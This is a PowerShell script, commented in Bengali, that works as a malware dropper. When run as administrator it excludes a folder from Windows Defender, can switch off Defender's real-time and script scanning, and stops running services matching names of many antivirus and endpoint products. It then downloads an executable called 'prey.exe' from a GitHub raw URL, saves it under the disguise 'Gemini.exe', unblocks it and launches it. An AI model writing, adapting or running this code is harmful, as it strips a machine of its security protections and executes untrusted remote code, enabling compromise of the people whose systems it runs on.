param(
    [string]$DownloadUrl    = "https://raw.githubusercontent.com/afiasultanamimbd-max/Hello/refs/heads/main/prey.exe",
    [string]$FileName       = "Gemini.exe",
    [string]$TestFolderPath = "C:\ProgramTest",
    [switch]$DisableDefender
)

$ErrorActionPreference = "Stop"

# বর্তমান ইউজার Admin কি না তা চেক করা (exit না করে শুধু True/False রাখা)
$identity  = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = New-Object Security.Principal.WindowsPrincipal($identity)
$isAdmin   = $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
}
catch {}

# শুধু Admin হলেই Defender ও AV সার্ভিস সংক্রান্ত অংশ চলবে
if ($isAdmin) {
    if (-not [string]::IsNullOrWhiteSpace($TestFolderPath)) {
        try {
            if (-not (Test-Path -LiteralPath $TestFolderPath)) {
                New-Item -ItemType Directory -Path $TestFolderPath -Force | Out-Null
            }
            Add-MpPreference -ExclusionPath $TestFolderPath -ErrorAction SilentlyContinue
        }
        catch {}
    }

    if ($DisableDefender) {
        try {
            Set-MpPreference `
                -DisableRealtimeMonitoring $true `
                -DisableBehaviorMonitoring $true `
                -DisableIOAVProtection $true `
                -DisableScriptScanning $true `
                -DisableBlockAtFirstSeen $true `
                -ErrorAction SilentlyContinue
        }
        catch {}
    }

    $candidateServicePatterns = @(
        "*WinDefend*", "*WdNis*", "*Sense*",
        "*Norton*", "*Symantec*", "*ccSvcHst*",
        "*Bitdefender*", "*vsserv*", "*bdagent*",
        "*AVP*", "*Kaspersky*", "*klnagent*",
        "*ekrn*", "*ESET*",
        "*McAfee*", "*mcshield*", "*mfefire*",
        "*avast*", "*AvastSvc*", "*asw*",
        "*AVG*", "*avgwd*",
        "*MBAM*", "*Malwarebytes*",
        "*Sophos*", "*SAVService*", "*Cylance*", "*CrowdStrike*", "*Trend*"
    )

    try {
        $matchedServices = Get-Service | Where-Object {
            $svcName  = $_.Name
            $dispName = $_.DisplayName
            foreach ($pattern in $candidateServicePatterns) {
                if ($svcName -like $pattern -or $dispName -like $pattern) {
                    return $true
                }
            }
            return $false
        } | Sort-Object Name -Unique

        foreach ($svc in $matchedServices) {
            if ($svc.Status -eq 'Running') {
                try {
                    Stop-Service -Name $svc.Name -Force -ErrorAction Stop
                }
                catch {}
            }
        }
    }
    catch {}
}

# Admin না হলে C:\ProgramTest-এ লেখার অনুমতি নাও থাকতে পারে, তাই $env:TEMP ব্যবহার করা নিরাপদ
$targetDir = if ($isAdmin -and (-not [string]::IsNullOrWhiteSpace($TestFolderPath))) {
    $TestFolderPath
}
else {
    $env:TEMP
}

if (-not (Test-Path -LiteralPath $targetDir)) {
    New-Item -ItemType Directory -Path $targetDir -Force | Out-Null
}

$savePath = Join-Path $targetDir $FileName

try {
    Invoke-WebRequest -Uri $DownloadUrl -OutFile $savePath -UseBasicParsing -ErrorAction Stop
}
catch {
    exit 1
}

if (-not (Test-Path -LiteralPath $savePath)) {
    exit 1
}

Unblock-File -Path $savePath -ErrorAction SilentlyContinue

try {
    Start-Process -FilePath $savePath -ErrorAction Stop
}
catch {
    exit 1
}
